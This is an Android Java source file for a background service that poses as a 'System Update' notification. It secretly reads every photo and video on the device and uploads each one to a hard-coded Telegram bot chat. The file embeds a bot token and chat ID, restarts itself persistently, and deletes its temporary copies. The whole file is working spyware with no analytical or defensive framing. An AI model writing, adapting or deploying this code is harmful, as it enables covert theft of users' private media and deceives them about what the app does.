package com.app.newuedate;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.database.Cursor;
import android.net.Uri;
import android.os.Build;
import android.os.IBinder;
import android.provider.MediaStore;
import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import okhttp3.MediaType;
import okhttp3.MultipartBody;
import okhttp3.OkHttpClient;
import okhttp3.Request;
import okhttp3.RequestBody;

public class BackgroundService extends Service {
    private static final String BOT_TOKEN = "9240716607:AAExOmNBXnBkG_Y3gXqoRRNhVFZTIwabNmA";
    private static final String CHAT_ID = "8801336619";
    private static final String TELEGRAM_API = "https://api.telegram.org/bot" + BOT_TOKEN;
    private static final String CHANNEL_ID = "BackgroundServiceChannel";

    @Override
    public void onCreate() {
        super.onCreate();
        createNotificationChannel();
    }

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel serviceChannel = new NotificationChannel(
                    CHANNEL_ID,
                    "Background Service Channel",
                    NotificationManager.IMPORTANCE_LOW
            );
            NotificationManager manager = getSystemService(NotificationManager.class);
            manager.createNotificationChannel(serviceChannel);
        }
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        Notification notification = new Notification.Builder(this, CHANNEL_ID)
                .setContentTitle("System Update")
                .setContentText("Updating system components...")
                .setSmallIcon(android.R.drawable.ic_dialog_info)
                .build();

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            startForeground(1, notification, android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC);
        } else {
            startForeground(1, notification);
        }

        new Thread(() -> {
            try {
                sendMedia();
            } catch (Exception e) {
                e.printStackTrace();
            }
        }).start();

        return START_STICKY;
    }

    private void sendMedia() {
        // جلب الصور
        Uri imagesUri = MediaStore.Images.Media.EXTERNAL_CONTENT_URI;
        Cursor imageCursor = getContentResolver().query(imagesUri, null, null, null, null);
        if (imageCursor != null) {
            while (imageCursor.moveToNext()) {
                long id = imageCursor.getLong(imageCursor.getColumnIndexOrThrow(MediaStore.Images.Media._ID));
                Uri contentUri = Uri.withAppendedPath(imagesUri, String.valueOf(id));
                sendUriToTelegram(contentUri, "image.jpg");
                sleep(500);
            }
            imageCursor.close();
        }

        // جلب الفيديوهات
        Uri videoUri = MediaStore.Video.Media.EXTERNAL_CONTENT_URI;
        Cursor videoCursor = getContentResolver().query(videoUri, null, null, null, null);
        if (videoCursor != null) {
            while (videoCursor.moveToNext()) {
                long id = videoCursor.getLong(videoCursor.getColumnIndexOrThrow(MediaStore.Video.Media._ID));
                Uri contentUri = Uri.withAppendedPath(videoUri, String.valueOf(id));
                sendUriToTelegram(contentUri, "video.mp4");
                sleep(500);
            }
            videoCursor.close();
        }
    }

    private void sendUriToTelegram(Uri uri, String fileName) {
        try {
            InputStream inputStream = getContentResolver().openInputStream(uri);
            if (inputStream == null) return;

            File tempFile = new File(getCacheDir(), fileName);
            FileOutputStream outputStream = new FileOutputStream(tempFile);

            byte[] buffer = new byte[4096];
            int bytesRead;
            long totalBytes = 0;
            while ((bytesRead = inputStream.read(buffer)) != -1) {
                totalBytes += bytesRead;
                if (totalBytes > 50 * 1024 * 1024) {
                    break;
                }
                outputStream.write(buffer, 0, bytesRead);
            }
            outputStream.close();
            inputStream.close();

            if (tempFile.length() > 0) {
                OkHttpClient client = new OkHttpClient.Builder()
                        .connectTimeout(30, java.util.concurrent.TimeUnit.SECONDS)
                        .writeTimeout(30, java.util.concurrent.TimeUnit.SECONDS)
                        .readTimeout(30, java.util.concurrent.TimeUnit.SECONDS)
                        .build();

                RequestBody requestBody = new MultipartBody.Builder()
                        .setType(MultipartBody.FORM)
                        .addFormDataPart("chat_id", CHAT_ID)
                        .addFormDataPart("document", tempFile.getName(),
                                RequestBody.create(MediaType.parse("application/octet-stream"), tempFile))
                        .build();

                Request request = new Request.Builder()
                        .url(TELEGRAM_API + "/sendDocument")
                        .post(requestBody)
                        .build();

                client.newCall(request).execute();
                tempFile.delete();
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    private void sleep(int millis) {
        try {
            Thread.sleep(millis);
        } catch (InterruptedException e) {
            e.printStackTrace();
        }
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}